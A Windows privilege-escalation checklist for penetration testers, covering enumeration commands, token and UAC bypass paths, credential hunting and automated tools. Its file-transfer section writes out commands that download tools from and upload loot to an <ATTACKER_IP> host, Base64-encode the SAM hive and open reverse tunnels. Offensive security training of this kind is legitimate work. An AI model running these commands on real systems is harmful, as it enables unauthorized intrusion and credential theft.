# Windows PrivEsc Checklist

Start with identity and privilege checks (`whoami /all`), check stored credentials and `AlwaysInstallElevated`, then review automated output (`winPEAS`, `PowerUp`, `Seatbelt`) as leads—always verify ACLs manually and record original state before modifying services, tasks, or registry keys.

---

## 1. First 60 Seconds (Quick Triage)

```cmd
whoami /all
hostname & systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type" /C:"Domain"
cmdkey /list
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" 2>nul
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated 2>nul
ipconfig /all & route print & netstat -ano
type "%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" 2>nul
```

| Finding | Immediate Next Step | Page |
|---|---|---|
| `SeImpersonate` / `SeAssignPrimaryToken` | `GodPotato` / `PrintSpoofer` / `JuicyPotatoNG` | [Tokens & Potato Attacks](tokens-and-potatoes.md) |
| `SeDebug` / `SeBackup` / `SeTakeOwnership` | LSASS dump, `reg save` / `robocopy /B`, `utilman` | [Credential Dumping](credential-dumping.md) |
| `Administrators` + `Medium Mandatory Level` | `fodhelper.exe` / `eventvwr.exe` / `SilentCleanup` | [Local PrivEsc — UAC Bypass](local-privesc.md#uac-bypass) |
| `cmdkey /list` or `Winlogon` `DefaultPassword` | `runas /savecred` or reuse across services | [Local PrivEsc — Credential Hunting](local-privesc.md#credential-hunting) |
| `AlwaysInstallElevated = 0x1` (both `HKCU` + `HKLM`) | `msfvenom -f msi` + `msiexec /quiet /qn` | [Local PrivEsc — AlwaysInstallElevated](local-privesc.md#alwaysinstallelevated) |
| Unquoted path / weak service ACL / writable bin | `accesschk64.exe` + `sc config` / binary swap | [Local PrivEsc — Service Misconfigs](local-privesc.md#service-misconfigurations) |
| Multi-homed host or `127.0.0.1` ports | Pivot (`Ligolo`/`Chisel`) or `netsh portproxy` | [Ligolo-ng](../forwarding/ligolo-ng.md) |

---

## 2. Priority Order & Decision Tree

1. **Tokens & Quick Creds:** `whoami /priv` -> `cmdkey /list` -> `Winlogon` autologon -> `AlwaysInstallElevated`.
2. **Services & Tasks:** Unquoted service paths -> weak service ACLs (`SERVICE_CHANGE_CONFIG`) -> writable binaries/registry `ImagePath` -> writable scheduled tasks/autoruns -> DLL hijacking (`PATH` / ProcMon).
3. **Credential Files & Local CVEs:** `Unattend.xml` / `web.config` / SYSVOL GPP `cpassword` / PS history / Wi-Fi / Vault -> `HiveNightmare` (`CVE-2021-36934`) / `PrintNightmare` (`CVE-2021-1675`) / third-party app CVEs.
4. **UAC Bypass & Kernel Exploits (Last Resort):** UAC bypass if Medium-IL admin; `Watson.exe` / `wes.py` only after verifying KBs.

---

## 3. Manual Enumeration Checklist (Phases 1–10)

### Identity, Users, Groups & Sessions

```cmd
whoami /priv
whoami /groups
net user & net user %USERNAME% & net user Administrator & net user Guest
wmic useraccount get name,sid,disabled,passwordexpires,passwordrequired
net localgroup & net localgroup administrators
net localgroup "Backup Operators" & net localgroup "Remote Management Users"
net accounts
qwinsta & query user
dir /b C:\Users\
```

```powershell
$PSVersionTable.PSVersion
Get-ExecutionPolicy -List
([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Get-LocalUser | Select-Object Name, Enabled, LastLogon, PasswordRequired, SID
Get-LocalGroupMember -Group 'Administrators'
```

### OS, Hotfixes, Drives, AV & Firewall

```cmd
wmic os get Caption,Version,BuildNumber,OSArchitecture /value
wmic qfe get Caption,Description,HotFixID,InstalledOn
wmic logicaldisk get DeviceID,FileSystem,FreeSpace,Size,VolumeName
net share & net use
sc query windefend & sc query Sense
wmic /namespace:\\root\securitycenter2 path antivirusproduct get displayName,pathToSignedProductExe,productState /value 2>nul
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Paths" 2>nul
netsh advfirewall show allprofiles state
```

```powershell
[Environment]::Is64BitOperatingSystem
Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object HotFixID, InstalledOn, Description
Get-MpComputerStatus 2>$null | Select-Object AMRunningMode, RealTimeProtectionEnabled, TamperProtectionEnabled
# Check writable %PATH% directories
$env:PATH.Split(';') | ForEach-Object { try { $f="$_\w.tmp"; [io.file]::OpenWrite($f).Close(); Remove-Item $f; Write-Host "[WRITABLE PATH] $_" } catch {} }
```

### Network, Internal Ports & Installed Software

```cmd
ipconfig /displaydns
arp -a
netstat -anob
type C:\Windows\System32\drivers\etc\hosts
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall /s | findstr /i "DisplayName\|DisplayVersion"
reg query HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s | findstr /i "DisplayName\|DisplayVersion"
tasklist /v
wmic service get name,displayname,pathname,startmode,startname
schtasks /query /fo LIST /v
```

| Local Listening Port | Service / Typical PrivEsc Path |
|---|---|
| `127.0.0.1:3306` | MySQL (`SELECT ... INTO OUTFILE` / UDF) |
| `127.0.0.1:5432` | PostgreSQL (`COPY ... FROM PROGRAM`) |
| `127.0.0.1:1433` | MSSQL (`sqlcmd -S localhost -E` -> `xp_cmdshell`; see [MSSQL](../services/mssql.md)) |
| `127.0.0.1:6379` | Redis (`redis-cli` unauthenticated -> cron/webshell) |
| `127.0.0.1:8080` / `8443` / `9200` / `27017` | Internal web / Elasticsearch / MongoDB (forward via `Chisel` / `Ligolo-ng`) |

> For detailed service ACL queries, scheduled task file ACLs, registry Run keys, credential-hunting paths, and `accesschk64.exe` exploitation commands, see [Local PrivEsc](local-privesc.md). For domain-joined enumeration and BloodHound collection, see [AD Enumeration](../ad/enumeration.md) and [SMB Credential Harvesting](../services/smb.md#credential-harvesting).

---

## 4. Automated Enumeration Tools

| Tool | Use Case | Core Commands |
|---|---|---|
| **WinPEAS** | Broad local triage | `.\winPEASany.exe quiet` / `.\winPEASany.exe > C:\Windows\Temp\wp.txt` (`systeminfo`, `userinfo`, `servicesinfo`, `windowscreds`, `filesinfo`) |
| **PowerUp** | PS service/reg/GPP checks | `. .\PowerUp.ps1; Invoke-AllChecks` (`Get-ServiceUnquoted`, `Get-ModifiableService`, `Get-ModifiableServiceFile`, `Get-RegistryAlwaysInstallElevated`) |
| **SharpUp** | C# PowerUp port | `.\SharpUp.exe audit` / `.\SharpUp.exe HijackablePaths` |
| **Seatbelt** | Host & cred situational awareness | `.\Seatbelt.exe -group=all -outputfile=seatbelt.txt` (`TokenPrivileges`, `CredEnum`, `WindowsVault`, `SavedRDPConnections`, `PowerShellHistory`, `Sysmon`) |
| **PrivescCheck** | PS audit + HTML/TXT report | `powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended"` |
| **Watson / WES-NG** | Missing KB -> CVE check | `.\Watson.exe` or `python3 wes.py sysinfo.txt -i "Privilege Escalation" --exploits-only` |
| **Metasploit** | Meterpreter post modules | `getsystem` / `run post/multi/recon/local_exploit_suggester` |

---

## 5. File Transfer & Port Forwarding Quick Reference

```bash
# Attacker host
python3 -m http.server 8080
sudo impacket-smbserver share $(pwd) -smb2support -username '<USERNAME>' -password '<PASSWORD>'
nc -nlvp 9001 > received.bin
```

```cmd
:: Download to target (PS / certutil / bitsadmin / SMB)
certutil -urlcache -split -f http://<ATTACKER_IP>:8080/winPEASany.exe C:\Windows\Temp\wp.exe
bitsadmin /transfer job http://<ATTACKER_IP>:8080/wp.exe C:\Windows\Temp\wp.exe
net use \\<ATTACKER_IP>\share /user:<USERNAME> <PASSWORD> & copy \\<ATTACKER_IP>\share\wp.exe C:\Windows\Temp\wp.exe
```

```powershell
# PowerShell download/upload & Base64 offline transfer
(New-Object Net.WebClient).DownloadFile('http://<ATTACKER_IP>:8080/wp.exe','C:\Windows\Temp\wp.exe')
Invoke-WebRequest -Uri 'http://<ATTACKER_IP>:8080/' -Method POST -InFile C:\Windows\Temp\loot.zip
[IO.File]::WriteAllBytes('C:\Windows\Temp\wp.exe', [Convert]::FromBase64String('<BASE64_STRING>'))
[Convert]::ToBase64String([IO.File]::ReadAllBytes('C:\Windows\Temp\SAM'))
```

```cmd
:: Port forward internal localhost services (Windows native portproxy or plink)
netsh interface portproxy add v4tov4 listenport=9999 listenaddress=0.0.0.0 connectport=3306 connectaddress=127.0.0.1
plink.exe -l <SSH_USER> -pw <PASSWORD> <ATTACKER_IP> -R 8080:127.0.0.1:8080
```

---

## 6. Post-`SYSTEM` Checklist & Cleanup

- Confirm context (`whoami && hostname && ipconfig`), check newly visible subnets (`route print`, `arp -a`), and harvest local hashes/secrets (`SAM`/`SYSTEM`/`SECURITY` or LSASS; see [Credential Dumping](credential-dumping.md)).
- Check domain status (`systeminfo | findstr Domain`, `net user /domain`) and pivot to [Lateral Movement](../lateral/README.md) or [AD Methodology](../ad/methodology.md).
- Always restore modified service paths, tasks, or registry keys and remove dropped tools (`C:\Windows\Temp\*`) once testing completes.
